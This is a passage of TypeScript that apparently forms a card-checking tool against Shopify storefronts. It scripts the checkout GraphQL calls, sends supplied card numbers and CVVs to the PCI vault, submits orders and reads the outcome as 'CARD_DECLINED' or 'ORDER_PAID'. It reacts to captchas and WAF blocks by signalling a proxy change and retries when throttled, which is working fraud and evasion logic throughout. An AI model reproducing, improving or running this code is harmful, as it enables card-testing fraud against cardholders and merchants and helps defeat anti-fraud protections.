    let deliveryStrategy = "";
    let noDeliveryMode = !cartRequiresShipping;
    let checkpointData: string | null = null;
    let paymentIdentifier: string | null = null;
    let paymentStableId: string | null = null;
    let paymentDueAt: unknown = null;
    let paymentSpecial: string | null = null;
    let variabilityTerms: unknown = null;
    let checkoutTotal: string | null = null;
    let totalAmount: string | null = null;
    let finalTotal = "0.00";

    const initialDelivery: Json = {
      deliveryLines: [initialShippingLine(street, negotiatedStableId)],
      noDeliveryRequired: [],
      useProgressiveRates: true,
      supportsSplitShipping: true,
    };
    if (noDeliveryMode) {
      initialDelivery.deliveryLines = [noneDeliveryLine(negotiatedStableId)];
    }

    const proposalVariables: Json = {
      sessionInput: { sessionToken: sst },
      queueToken: queueToken || "",
      changesetTokens: [],
      discounts: { lines: [], acceptUnexpectedDiscounts: true },
      delivery: initialDelivery,
      deliveryExpectations: { deliveryExpectationLines: [] },
      merchandise: {
        merchandiseLines: [
          {
            stableId,
            merchandise: {
              productVariantReference: {
                id: `gid://shopify/ProductVariantMerchandise/${merch}`,
                variantId: `gid://shopify/ProductVariant/${variantIdFinal}`,
                properties: [],
                sellingPlanId: null,
                sellingPlanDigest: null,
              },
            },
            quantity: { items: { value: 1 } },
            expectedTotalPrice: { any: true },
            lineComponentsSource: null,
            lineComponents: [],
          },
        ],
      },
      payment: {
        totalAmount: { any: true },
        paymentLines: [],
        billingAddress: { streetAddress: { ...street } },
        creditCardBin: ccBin(card.number),
        allowStoreCredit: false,
      },
      buyerIdentity: {
        customer: { presentmentCurrency: currency, countryCode },
        email: buyer.email,
        emailChanged: false,
        phoneCountryCode: countryCode,
        phone: buyer.phone,
        marketingConsent: [{ email: { consentState: "DECLINED", value: buyer.email } }],
        messagingMarketingConsent: {
          consentState: "DECLINED",
          countryCode,
          disclosureCountryCode: countryCode,
        },
        shopPayOptInPhone: { countryCode },
        rememberMe: false,
      },
      tip: { tipLines: [] },
      taxes: {
        proposedAllocations: null,
        proposedTotalAmount: { any: true },
        proposedTotalIncludedAmount: null,
        proposedMixedStateTotalAmount: null,
        proposedExemptions: [],
      },
      note: { message: null, customAttributes: [] },
      localizationExtension: { fields: [] },
      nonNegotiableTerms: null,
      scriptFingerprint: {
        signature: scriptSig.signature || null,
        signatureUuid: scriptSig.signatureUuid || null,
        lineItemScriptChanges: [],
        paymentScriptChanges: [],
        shippingScriptChanges: [],
      },
      optionalDuties: { buyerRefusesDuties: false },
    };
    if (transformerFp) proposalVariables.transformerFingerprintV2 = transformerFp;

    const proposalPayload: Record<string, unknown> = {
      variables: proposalVariables,
      operationName: "Proposal",
    };

    // ── P1 ──────────────────────────────────────────────────────
    let p1 = await gqlCall(session, "Proposal", gqlHeaders, proposalPayload, checkoutText, checkoutOrigin, buildId || null);
    if (p1.text === "Change Proxy") {
      return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: priceFallback, currency };
    }
    if (isWafBlock(p1.text)) {
      return { success: false, message: "Change Proxy (WAF on P1)", gateway: gatewayFinal, price: priceFallback, currency };
    }
    if (isCaptchaRequired(p1.text)) {
      void extractRealErrorFromText(p1.text);
      return { success: false, message: "CARD_DECLINED", gateway: gatewayFinal, price: priceFallback, currency };
    }
    let p1Json: Json;
    try {
      p1Json = asRecord(JSON.parse(p1.text));
    } catch {
      if (looksLikeConnectionError(p1.text) || looksLikeBlockOrThrottle(p1.text)) {
        return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: priceFallback, currency };
      }
      return { success: false, message: "Failed to parse proposal response", gateway: gatewayFinal, price: priceFallback, currency };
    }
    if (Array.isArray(p1Json.errors) && p1Json.errors.length > 0) {
      const first = asRecord(p1Json.errors[0]);
      return { success: false, message: `GraphQL Error: ${asString(first.message) || "unknown"}`, gateway: gatewayFinal, price: priceFallback, currency };
    }

    let result = negotiateResult(p1Json);
    let resultType = asString(result.__typename);
    if (resultType === "CheckpointDenied") {
      return { success: false, message: "Checkpoint Denied", gateway: gatewayFinal, price: priceFallback, currency };
    }
    if (resultType === "Throttled") {
      let throttledOk = false;
      for (let attempt = 0; attempt < 3; attempt += 1) {
        const wait = Math.max(Number(result.pollAfter) || 2, 2) + attempt * 1.5;
        await Bun.sleep(wait * 1000);
        p1 = await gqlCall(session, "Proposal", gqlHeaders, proposalPayload, checkoutText, checkoutOrigin, buildId || null);
        if (p1.text === "Change Proxy") {
          return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: priceFallback, currency };
        }
        if (isWafBlock(p1.text)) {
          return { success: false, message: "Change Proxy (WAF on P1-throttle)", gateway: gatewayFinal, price: priceFallback, currency };
        }
        let tj: Json;
        try {
          tj = asRecord(JSON.parse(p1.text));
        } catch {
          continue;
        }
        if (Array.isArray(tj.errors) && tj.errors.length > 0) {
          return { success: false, message: `GraphQL Error: ${asString(asRecord(tj.errors[0]).message) || "unknown"}`, gateway: gatewayFinal, price: priceFallback, currency };
        }
        p1Json = tj;
        result = negotiateResult(tj);
        resultType = asString(result.__typename);
        if (resultType !== "Throttled") {
          throttledOk = true;
          break;
        }
      }
      if (!throttledOk) {
        return { success: false, message: "Throttled", gateway: gatewayFinal, price: priceFallback, currency };
      }
    }

    if (resultType === "NegotiationResultFailed") {
      let realErr = extractRealErrorFromText(p1.text);
      const upperErr = (realErr ?? "").toUpperCase();
      if (upperErr.includes("INVALID_VARIABLE")) {
        await Bun.sleep(400);
        delete proposalVariables.checkpointData;
        proposalVariables.queueToken = queueToken || "";
        p1 = await gqlCall(session, "Proposal", gqlHeaders, proposalPayload, checkoutText, checkoutOrigin, buildId || null);
        if (p1.text === "Change Proxy") {
          return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: priceFallback, currency };
        }
        if (isWafBlock(p1.text)) {
          return { success: false, message: "Change Proxy (WAF on P1-retry)", gateway: gatewayFinal, price: priceFallback, currency };
        }
        try {
          p1Json = asRecord(JSON.parse(p1.text));
        } catch {
          if (looksLikeBlockOrThrottle(p1.text)) {
            return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: priceFallback, currency };
          }
          return { success: false, message: "Failed to parse proposal response", gateway: gatewayFinal, price: priceFallback, currency };
        }
        if (Array.isArray(p1Json.errors) && p1Json.errors.length > 0) {
          return { success: false, message: `GraphQL Error: ${asString(asRecord(p1Json.errors[0]).message) || "unknown"}`, gateway: gatewayFinal, price: priceFallback, currency };
        }
        result = negotiateResult(p1Json);
        resultType = asString(result.__typename);
        if (resultType === "NegotiationResultFailed") {
          realErr = extractRealErrorFromText(p1.text);
          return { success: false, message: realErr ?? "NEGOTIATION_FAILED", gateway: gatewayFinal, price: priceFallback, currency };
        }
      } else {
        return { success: false, message: realErr ?? "NEGOTIATION_FAILED", gateway: gatewayFinal, price: priceFallback, currency };
      }
    }

    checkpointData = asString(result.checkpointData) || null;
    const queueTokenNext = asString(result.queueToken);
    if (queueTokenNext) {
      proposalVariables.queueToken = queueTokenNext;
      gqlHeaders["x-checkout-queue-token"] = queueTokenNext;
    }
    if (checkpointData) proposalVariables.checkpointData = checkpointData;

    let seller = asRecord(result.sellerProposal);
    if (hasActiveCaptcha(seller)) {
      return { success: false, message: "CARD_DECLINED", gateway: gatewayFinal, price: priceFallback, currency };
    }

    const buyerProposal = asRecord(result.buyerProposal);
    const buyerLines = asArray(asRecord(buyerProposal.merchandise).merchandiseLines);
    if (buyerLines.length > 0) {
      const bsid = asString(asRecord(buyerLines[0]).stableId);
      if (bsid) negotiatedStableId = bsid;
    }
    const sellerLines = asArray(asRecord(seller.merchandise).merchandiseLines);
    if (sellerLines.length > 0) {
      const msid = asString(asRecord(sellerLines[0]).stableId);
      if (msid) negotiatedStableId = msid;
    }
    const deliveryData = asRecord(seller.delivery);
    let deliveryTypeName = asString(deliveryData.__typename);
    const firstDeliveryLine = asArray(deliveryData.deliveryLines).map(asRecord)[0] ?? {};
    const merchStable = extractMerchStableId(firstDeliveryLine);
    if (merchStable) negotiatedStableId = merchStable;
    const requiresShippingLine = extractRequiresShippingFromLine(firstDeliveryLine);
    const strategyHandle = resolveDeliveryStrategy(firstDeliveryLine);
    if (strategyHandle) deliveryStrategy = strategyHandle;

    if (deliveryTypeName === "FilledDeliveryTerms" && seller.isShippingRequired === false) {
      noDeliveryMode = true;
    } else if (deliveryTypeName === "FilledDeliveryTerms" && requiresShippingLine === false) {
      noDeliveryMode = true;
    }

    if (deliveryTypeName === "PendingTerms") {
      await Bun.sleep(700);
      p1 = await gqlCall(session, "Proposal", gqlHeaders, proposalPayload, checkoutText, checkoutOrigin, buildId || null);
      if (p1.text === "Change Proxy") {
        return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: priceFallback, currency };
      }
      if (isWafBlock(p1.text)) {
        return { success: false, message: "Change Proxy (WAF on P1-retry)", gateway: gatewayFinal, price: priceFallback, currency };
      }
      if (isCaptchaRequired(p1.text)) {
        return { success: false, message: "CARD_DECLINED", gateway: gatewayFinal, price: priceFallback, currency };
      }
      try {
        const pj = asRecord(JSON.parse(p1.text));
        const r = negotiateResult(pj);
        const pjQueue = asString(r.queueToken);
        if (pjQueue) {
          proposalVariables.queueToken = pjQueue;
          gqlHeaders["x-checkout-queue-token"] = pjQueue;
        }
        const pjCheckpoint = asString(r.checkpointData);
        if (pjCheckpoint) {
          checkpointData = pjCheckpoint;
          proposalVariables.checkpointData = pjCheckpoint;
        }
        seller = asRecord(r.sellerProposal);
        const pd = asRecord(seller.delivery);
        deliveryTypeName = asString(pd.__typename);
        const dl = asArray(pd.deliveryLines).map(asRecord)[0] ?? {};
        const h = resolveDeliveryStrategy(dl);
        if (h) deliveryStrategy = h;
        const sid = extractMerchStableId(dl);
        if (sid) negotiatedStableId = sid;
      } catch {
        // ignore
      }
    }

    if (deliveryTypeName === "UnavailableTerms" && !noDeliveryMode) {
      try {
        const nonePayloadVariables: Json = {
          ...proposalVariables,
          delivery: {
            deliveryLines: [noneDeliveryLine(negotiatedStableId)],
            noDeliveryRequired: [],
            useProgressiveRates: true,
            interfaceFlow: "SHOPIFY",
            supportsSplitShipping: true,
          },
        };
        const noneOutcome = await gqlCall(
          session,
          "Proposal",
          gqlHeaders,
          { variables: nonePayloadVariables, operationName: "Proposal" },
          checkoutText,
          checkoutOrigin,
          buildId || null,
        );
        if (noneOutcome.text && noneOutcome.text !== "Change Proxy") {
          const nj = asRecord(JSON.parse(noneOutcome.text));
          const nr = negotiateResult(nj);
          const ns = asRecord(nr.sellerProposal);
          const nd = asRecord(ns.delivery);
          const ndt = asString(nd.__typename);
          const nct =
            positiveAmount(asRecord(asRecord(ns.checkoutTotal).value).amount) ??
            positiveAmount(asRecord(asRecord(ns.total).value).amount);
          if (ndt === "FilledDeliveryTerms" || nct) {
            noDeliveryMode = true;
            const nQueue = asString(nr.queueToken);
            if (nQueue) {
              proposalVariables.queueToken = nQueue;
              gqlHeaders["x-checkout-queue-token"] = nQueue;
            }
            const nCheckpoint = asString(nr.checkpointData);
            if (nCheckpoint) {
              checkpointData = nCheckpoint;
              proposalVariables.checkpointData = nCheckpoint;
            }
            const amtN = extractAmountsFromSeller(ns);
            if (amtN.checkoutTotal) checkoutTotal = amtN.checkoutTotal;
            if (amtN.total) totalAmount = amtN.total;
            if (amtN.paymentIdentifier) paymentIdentifier = amtN.paymentIdentifier;
            if (amtN.gateway) gatewayFinal = amtN.gateway;
            if (amtN.paymentStableId) paymentStableId = amtN.paymentStableId;
            if (amtN.paymentDueAt !== null && amtN.paymentDueAt !== undefined) paymentDueAt = amtN.paymentDueAt;
            if (amtN.paymentSpecial) paymentSpecial = amtN.paymentSpecial;
            if (amtN.flexibilityTerms) variabilityTerms = amtN.flexibilityTerms;
            seller = ns;
          }
        }
      } catch {
        // ignore
      }
    }

    let activeDeliveryInput: Json;
    if (noDeliveryMode) {
      activeDeliveryInput = {
        deliveryLines: [noneDeliveryLine(negotiatedStableId)],
        noDeliveryRequired: [],
        useProgressiveRates: true,
        interfaceFlow: "SHOPIFY",
        supportsSplitShipping: true,
      };
    } else {
      activeDeliveryInput = {
        deliveryLines: [shippingDeliveryLine(negotiatedStableId, deliveryStrategy, street)],
        noDeliveryRequired: [],
        useProgressiveRates: true,
        interfaceFlow: "SHOPIFY",
        supportsSplitShipping: true,
      };
    }
    proposalVariables.delivery = activeDeliveryInput;
    asRecord(proposalVariables.payment).billingAddress = { streetAddress: { ...street } };
    void seller;
    void pageId;
    void attemptToken;
    void variabilityTerms;

    // ── P2 ──────────────────────────────────────────────────────
    p1 = await gqlCall(session, "Proposal", gqlHeaders, proposalPayload, checkoutText, checkoutOrigin, buildId || null);
    if (p1.text === "Change Proxy") {
      return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: priceFallback, currency };
    }
    if (isWafBlock(p1.text)) {
      return { success: false, message: "Change Proxy (WAF on P2)", gateway: gatewayFinal, price: priceFallback, currency };
    }
    if (isCaptchaRequired(p1.text)) {
      return { success: false, message: "CARD_DECLINED", gateway: gatewayFinal, price: priceFallback, currency };
    }
    let p2Json: Json;
    try {
      p2Json = asRecord(JSON.parse(p1.text));
    } catch {
      if (looksLikeConnectionError(p1.text)) {
        return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: priceFallback, currency };
      }
      return { success: false, message: "Delivery parse error", gateway: gatewayFinal, price: priceFallback, currency };
    }
    if (Array.isArray(p2Json.errors) && p2Json.errors.length > 0) {
      return { success: false, message: `Delivery error: ${asString(asRecord(p2Json.errors[0]).message)}`, gateway: gatewayFinal, price: priceFallback, currency };
    }
    const r2 = negotiateResult(p2Json);
    const s2 = asRecord(r2.sellerProposal);
    if (hasActiveCaptcha(s2)) {
      return { success: false, message: "CARD_DECLINED", gateway: gatewayFinal, price: priceFallback, currency };
    }
    const q2 = asString(r2.queueToken);
    if (q2) {
      proposalVariables.queueToken = q2;
      gqlHeaders["x-checkout-queue-token"] = q2;
    }
    const c2 = asString(r2.checkpointData);
    if (c2) {
      checkpointData = c2;
      proposalVariables.checkpointData = c2;
    }

    let amt = extractAmountsFromSeller(s2);
    checkoutTotal = amt.checkoutTotal;
    totalAmount = amt.total;
    paymentIdentifier = amt.paymentIdentifier || null;
    if (amt.gateway) gatewayFinal = amt.gateway;
    paymentStableId = amt.paymentStableId;
    paymentDueAt = amt.paymentDueAt;
    paymentSpecial = amt.paymentSpecial;
    if (amt.flexibilityTerms) variabilityTerms = amt.flexibilityTerms;
    let deliveryUnavailable = asString(asRecord(s2.delivery).__typename) === "UnavailableTerms";

    const needsTotalPoll =
      positiveAmount(checkoutTotal) === null && positiveAmount(totalAmount) === null;
    if (needsTotalPoll) {
      for (let pollIdx = 0; pollIdx < P2_TOTAL_POLL_MAX; pollIdx += 1) {
        await Bun.sleep(Math.min(600 + 150 * pollIdx, 1200));
        p1 = await gqlCall(session, "Proposal", gqlHeaders, proposalPayload, checkoutText, checkoutOrigin, buildId || null);
        if (p1.text === "Change Proxy") {
          return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: priceFallback, currency };
        }
        if (isWafBlock(p1.text)) {
          return { success: false, message: "Change Proxy (WAF on total-poll)", gateway: gatewayFinal, price: priceFallback, currency };
        }
        if (isCaptchaRequired(p1.text)) {
          return { success: false, message: "CARD_DECLINED", gateway: gatewayFinal, price: priceFallback, currency };
        }
        try {
          const pj = asRecord(JSON.parse(p1.text));
          const rTp = negotiateResult(pj);
          const sTp = asRecord(rTp.sellerProposal);
          const qTp = asString(rTp.queueToken);
          if (qTp) {
            proposalVariables.queueToken = qTp;
            gqlHeaders["x-checkout-queue-token"] = qTp;
          }
          const cTp = asString(rTp.checkpointData);
          if (cTp) {
            checkpointData = cTp;
            proposalVariables.checkpointData = cTp;
          }
          amt = extractAmountsFromSeller(sTp);
          if (amt.checkoutTotal) checkoutTotal = amt.checkoutTotal;
          if (amt.total) totalAmount = amt.total;
          if (amt.paymentIdentifier) paymentIdentifier = amt.paymentIdentifier;
          if (amt.gateway) gatewayFinal = amt.gateway;
          if (amt.paymentStableId) paymentStableId = amt.paymentStableId;
          if (amt.paymentDueAt !== null && amt.paymentDueAt !== undefined) paymentDueAt = amt.paymentDueAt;
          if (amt.paymentSpecial) paymentSpecial = amt.paymentSpecial;
          if (amt.flexibilityTerms) variabilityTerms = amt.flexibilityTerms;
          deliveryUnavailable = asString(asRecord(sTp.delivery).__typename) === "UnavailableTerms";
          if (positiveAmount(checkoutTotal) || positiveAmount(totalAmount)) break;
        } catch {
          continue;
        }
      }
    }

    const resolvedTotal = positiveAmount(checkoutTotal) ?? positiveAmount(totalAmount);
    if (resolvedTotal === null) {
      if (deliveryUnavailable) {
        return { success: false, message: "DELIVERY_UNAVAILABLE", gateway: gatewayFinal, price: priceFallback, currency };
      }
      return { success: false, message: "TOTAL_NOT_RESOLVED", gateway: gatewayFinal, price: priceFallback, currency };
    }
    finalTotal = Number(resolvedTotal).toFixed(2);
    const reportTotal = finalTotal;

    if (!paymentIdentifier) {
      return { success: false, message: "No valid payment method", gateway: gatewayFinal, price: reportTotal, currency };
    }

    // ── Vault ────────────────────────────────────────────────────
    const ccSpaced = ccDigits(card.number).replace(/(\d{4})(?=\d)/g, "$1 ");
    const vaultPayload = {
      credit_card: {
        number: ccSpaced,
        month: card.month,
        year: card.year,
        verification_value: card.cvv,
        start_month: null,
        start_year: null,
        issue_number: "",
        name: `${firstName} ${lastName}`,
      },
      payment_session_scope: ourl.replace("https://", "").replace("http://", "").replace("www.", ""),
    };
    const vaultReferer = `https://checkout.pci.shopifyinc.com/build/${pciBuild}/number-ltr.html?identifier=&locationURL=`;
    const vaultHeaders: Record<string, string> = {
      accept: "application/json",
      "content-type": "application/json",
      origin: "https://checkout.pci.shopifyinc.com",
      referer: vaultReferer,
      "sec-fetch-dest": "empty",
      "sec-fetch-mode": "cors",
      "sec-fetch-site": "same-origin",
    };
    if (identSig) vaultHeaders["shopify-identification-signature"] = identSig;

    let vaultToken: string | null = null;
    let vaultLastError: string | null = null;
    for (let attempt = 0; attempt < 2; attempt += 1) {
      try {
        const response = await session.request("https://checkout.pci.shopifyinc.com/sessions", {
          method: "POST",
          headers: vaultHeaders,
          body: JSON.stringify(vaultPayload),
        });
        if (response.status === 429) {
          await Bun.sleep(500);
          continue;
        }
        if (response.status !== 200 && response.status !== 201) {
          vaultLastError = `PCI HTTP ${response.status}`;
          await Bun.sleep(400);
          continue;
        }
        const payload = (await response.json()) as unknown;
        const id = asString(asRecord(payload).id);
        if (id) {
          vaultToken = id;
          break;
        }
        vaultLastError = "PCI id missing";
        await Bun.sleep(400);
      } catch (error) {
        vaultLastError = `PCI error: ${String((error as Error).message)}`;
        await Bun.sleep(500);
      }
    }
    if (!vaultToken) {
      if (vaultLastError && looksLikeConnectionError(vaultLastError)) {
        return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: reportTotal, currency };
      }
      return { success: false, message: vaultLastError ?? "PCI failed", gateway: gatewayFinal, price: reportTotal, currency };
    }

    // ── P3 ──────────────────────────────────────────────────────
    const p3Line: Json = {
      paymentMethod: paymentMethodWrapper({
        paymentMethodIdentifier: paymentIdentifier,
        sessionId: vaultToken,
        billingAddress: { streetAddress: { ...street } },
        cardSource: null,
      }),
      amount: { any: true },
      dueAt: null,
    };
    proposalVariables.delivery = activeDeliveryInput;
    proposalVariables.payment = {
      totalAmount: { any: true },
      paymentLines: [p3Line],
      billingAddress: { streetAddress: { ...street } },
      creditCardBin: ccBin(card.number),
      allowStoreCredit: false,
    };

    const p3 = await gqlCall(session, "Proposal", gqlHeaders, proposalPayload, checkoutText, checkoutOrigin, buildId || null);
    if (p3.text === "Change Proxy") {
      return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: reportTotal, currency };
    }
    if (isWafBlock(p3.text)) {
      return { success: false, message: "Change Proxy (WAF on P3)", gateway: gatewayFinal, price: reportTotal, currency };
    }
    if (isCaptchaRequired(p3.text)) {
      return { success: false, message: "CARD_DECLINED", gateway: gatewayFinal, price: reportTotal, currency };
    }
    try {
      const p3Json = asRecord(JSON.parse(p3.text));
      const p3Result = negotiateResult(p3Json);
      const q3 = asString(p3Result.queueToken);
      if (q3) {
        proposalVariables.queueToken = q3;
        gqlHeaders["x-checkout-queue-token"] = q3;
      }
      const c3 = asString(p3Result.checkpointData);
      if (c3) {
        checkpointData = c3;
        proposalVariables.checkpointData = c3;
      }
      const p3Seller = asRecord(p3Result.sellerProposal);
      if (hasActiveCaptcha(p3Seller)) {
        return { success: false, message: "CARD_DECLINED", gateway: gatewayFinal, price: reportTotal, currency };
      }
      const amt3 = extractAmountsFromSeller(p3Seller);
      if (amt3.paymentIdentifier) paymentIdentifier = amt3.paymentIdentifier;
      if (amt3.gateway) gatewayFinal = amt3.gateway;
      if (amt3.paymentStableId) paymentStableId = amt3.paymentStableId;
      if (amt3.paymentDueAt !== null && amt3.paymentDueAt !== undefined) paymentDueAt = amt3.paymentDueAt;
      if (amt3.paymentSpecial) paymentSpecial = amt3.paymentSpecial;
      if (amt3.flexibilityTerms) variabilityTerms = amt3.flexibilityTerms;
      const newTotal = positiveAmount(amt3.checkoutTotal) ?? positiveAmount(amt3.total);
      if (newTotal) finalTotal = Number(newTotal).toFixed(2);
    } catch {
      // ignore
    }

    // ── Submit ───────────────────────────────────────────────────
    const paymentLine: Json = {
      paymentMethod: paymentMethodWrapper({
        paymentMethodIdentifier: paymentIdentifier,
        sessionId: vaultToken,
        billingAddress: { streetAddress: { ...street } },
        cardSource: null,
      }),
      amount: money(finalTotal, currency),
      dueAt: paymentDueAt,
    };
    if (paymentStableId) paymentLine.stableId = paymentStableId;
    if (paymentSpecial) paymentLine.specialInstructions = paymentSpecial;

    const paymentBlock: Json = {
      totalAmount: { any: true },
      paymentLines: [paymentLine],
      billingAddress: { streetAddress: { ...street } },
      creditCardBin: ccBin(card.number),
      allowStoreCredit: false,
    };

    const submitInput: Json = {
      sessionInput: { sessionToken: sst },
      queueToken: asString(proposalVariables.queueToken) || queueToken || "",
      discounts: { lines: [], acceptUnexpectedDiscounts: true },
      delivery: activeDeliveryInput,
      merchandise: {
        merchandiseLines: [
          {
            stableId: negotiatedStableId || "1",
            merchandise: {
              productVariantReference: {
                id: `gid://shopify/ProductVariantMerchandise/${merch}`,
                variantId: `gid://shopify/ProductVariant/${variantIdFinal}`,
                properties: [],
                sellingPlanId: null,
                sellingPlanDigest: null,
              },
            },
            quantity: { items: { value: 1 } },
            expectedTotalPrice: { any: true },
            lineComponentsSource: null,
            lineComponents: [],
          },
        ],
      },
      memberships: { memberships: [] },
      payment: paymentBlock,
      buyerIdentity: {
        customer: { presentmentCurrency: currency, countryCode },
        email: buyer.email,
        emailChanged: false,
        phoneCountryCode: countryCode,
        marketingConsent: [{ email: { consentState: "DECLINED", value: buyer.email } }],
        messagingMarketingConsent: {
          consentState: "DECLINED",
          countryCode,
          disclosureCountryCode: countryCode,
        },
        shopPayOptInPhone: { number: "", countryCode },
        rememberMe: false,
      },
      tip: { tipLines: [] },
      taxes: {
        proposedAllocations: null,
        proposedTotalAmount: { any: true },
        proposedTotalIncludedAmount: null,
        proposedMixedStateTotalAmount: null,
        proposedExemptions: [],
      },
      note: { message: null, customAttributes: [] },
      localizationExtension: { fields: [] },
      shopPayArtifact: { optIn: { vaultEmail: "", vaultPhone: "", optInSource: "REMEMBER_ME" } },
      nonNegotiableTerms: null,
      scriptFingerprint: {
        signature: scriptSig.signature || null,
        signatureUuid: scriptSig.signatureUuid || null,
        lineItemScriptChanges: [],
        paymentScriptChanges: [],
        shippingScriptChanges: [],
      },
      optionalDuties: { buyerRefusesDuties: false },
      cartMetafields: [],
    };
    if (checkpointData) submitInput.checkpointData = checkpointData;
    if (transformerFp) submitInput.transformerFingerprintV2 = transformerFp;

    const submitPayload: Record<string, unknown> = {
      variables: { input: submitInput, attemptToken },
      operationName: "SubmitForCompletion",
      query: RAW_SUBMIT,
    };

    const rawUrl = `https://${checkoutOrigin}/checkouts/unstable/graphql`;
    let submitText = "";
    try {
      const response = await session.request(rawUrl, {
        method: "POST",
        headers: gqlHeaders,
        body: JSON.stringify(submitPayload),
      });
      submitText = await response.text();
    } catch {
      return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: reportTotal, currency };
    }
    if (isWafBlock(submitText)) {
      return { success: false, message: "Change Proxy (WAF on submit)", gateway: gatewayFinal, price: reportTotal, currency };
    }
    if (isCaptchaRequired(submitText)) {
      return { success: false, message: "CARD_DECLINED", gateway: gatewayFinal, price: reportTotal, currency };
    }

    if (
      submitText.includes("TAX_NEW_TAX_MUST_BE_ACCEPTED") ||
      submitText.includes("Your order total has changed") ||
      submitText.includes("TOTAL_NEW_TOTAL_MUST_BE_ACCEPTED")
    ) {
      await Bun.sleep(700);
      const retryProposal = await gqlCall(session, "Proposal", gqlHeaders, proposalPayload, checkoutText, checkoutOrigin, buildId || null);
      if (retryProposal.text === "Change Proxy") {
        return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: reportTotal, currency };
      }
      if (isWafBlock(retryProposal.text)) {
        return { success: false, message: "Change Proxy (WAF on tax-retry)", gateway: gatewayFinal, price: reportTotal, currency };
      }
      if (isCaptchaRequired(retryProposal.text)) {
        return { success: false, message: "CARD_DECLINED", gateway: gatewayFinal, price: reportTotal, currency };
      }
      const rj = asRecord(JSON.parse(retryProposal.text));
      const rrt = negotiateResult(rj);
      const srt = asRecord(rrt.sellerProposal);
      const qrt = asString(rrt.queueToken);
      if (qrt) gqlHeaders["x-checkout-queue-token"] = qrt;
      const crt = asString(rrt.checkpointData);
      if (crt) checkpointData = crt;
      const arr = extractAmountsFromSeller(srt);
      const newTotal = positiveAmount(arr.checkoutTotal) ?? positiveAmount(arr.total) ?? finalTotal;
      if (arr.paymentDueAt !== null && arr.paymentDueAt !== undefined) paymentDueAt = arr.paymentDueAt;
      if (arr.paymentStableId) paymentStableId = arr.paymentStableId;
      if (arr.paymentSpecial) paymentSpecial = arr.paymentSpecial;
      finalTotal = Number(newTotal).toFixed(2);
      const payment = asRecord(submitInput.payment);
      payment.totalAmount = { any: true };
      const paymentLines = asArray(payment.paymentLines).map(asRecord);
      const firstLine = paymentLines[0] as Json | undefined;
      if (firstLine) {
        firstLine.amount = money(finalTotal, currency);
        firstLine.dueAt = paymentDueAt;
        if (paymentStableId) firstLine.stableId = paymentStableId;
        if (paymentSpecial) firstLine.specialInstructions = paymentSpecial;
      }
      submitInput.payment = payment;
      if (checkpointData) submitInput.checkpointData = checkpointData;
      const retrySubmit = await gqlCall(
        session,
        "SubmitForCompletion",
        gqlHeaders,
        { variables: { input: submitInput, attemptToken }, operationName: "SubmitForCompletion" },
        checkoutText,
        checkoutOrigin,
        buildId || null,
      );
      submitText = retrySubmit.text;
      if (submitText === "Change Proxy") {
        return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: reportTotal, currency };
      }
      if (isCaptchaRequired(submitText)) {
        return { success: false, message: "CARD_DECLINED", gateway: gatewayFinal, price: reportTotal, currency };
      }
    }

    if (submitText.includes("The requested payment method is not available.")) {
      return { success: false, message: "Payment method not available", gateway: gatewayFinal, price: reportTotal, currency };
    }

    let sjr: Json;
    try {
      sjr = asRecord(JSON.parse(submitText));
    } catch {
      if (looksLikeConnectionError(submitText) || looksLikeBlockOrThrottle(submitText)) {
        return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: reportTotal, currency };
      }
      const realErr = extractRealErrorFromText(submitText);
      return { success: false, message: realErr ?? "Bad submit response", gateway: gatewayFinal, price: reportTotal, currency };
    }
    if (Array.isArray(sjr.errors) && sjr.errors.length > 0) {
      const realErr = extractRealErrorFromText(submitText);
      return { success: false, message: realErr ?? "Submit GraphQL error", gateway: gatewayFinal, price: reportTotal, currency };
    }

    const submitData = asRecord(asRecord(sjr.data).submitForCompletion);
    const resultTypename = asString(submitData.__typename);
    const receipt = asRecord(submitData.receipt);

    let rid: string | null = null;
    if (
      resultTypename === "SubmitSuccess" ||
      resultTypename === "SubmittedForCompletion" ||
      resultTypename === "SubmitAlreadyAccepted"
    ) {
      if (asString(receipt.__typename) === "ProcessedReceipt") {
        return { success: true, message: "ORDER_PAID", gateway: gatewayFinal, price: reportTotal, currency };
      }
      rid = asString(receipt.id) || null;
    } else if (resultTypename === "SubmitRejected") {
      const errs = asArray(submitData.errors).map(asRecord);
      if (errs.length > 0) {
        const first = errs[0] as Json;
        const code = asString(first.code) || "SUBMIT_REJECTED";
        const detail =
          asString(first.localizedMessage) ||
          asString(first.nonLocalizedMessage) ||
          asString(first.message);
        return {
          success: false,
          message: detail ? `${code}: ${detail}` : code,
          gateway: gatewayFinal,
          price: reportTotal,
          currency,
        };
      }
      return { success: false, message: "SUBMIT_REJECTED", gateway: gatewayFinal, price: reportTotal, currency };
    } else if (resultTypename === "SubmitFailed") {
      return { success: false, message: asString(submitData.reason) || "SUBMIT_FAILED", gateway: gatewayFinal, price: reportTotal, currency };
    } else if (resultTypename === "TooManyRequests") {
      return { success: false, message: "TOO_MANY_REQUESTS", gateway: gatewayFinal, price: reportTotal, currency };
    } else if (resultTypename === "Throttled") {
      await Bun.sleep(700);
      return { success: false, message: "Throttled", gateway: gatewayFinal, price: reportTotal, currency };
    } else if (resultTypename === "CheckpointDenied") {
      return { success: false, message: "CheckpointDenied", gateway: gatewayFinal, price: reportTotal, currency };
    }

    if (!rid) {
      const realErr = extractRealErrorFromText(submitText);
      return { success: false, message: realErr ?? `No receipt (${resultTypename})`, gateway: gatewayFinal, price: reportTotal, currency };
    }

    // ── Poll ─────────────────────────────────────────────────────
    const pollPayload = {
      variables: { receiptId: rid },
      operationName: "PollForReceipt",
      query: RAW_POLL,
    };
    let lastServerDelay: number | null = null;
    for (let attempt = 0; attempt < RECEIPT_POLL_MAX + 2; attempt += 1) {
      if (attempt === 0) {
        await Bun.sleep(1000);
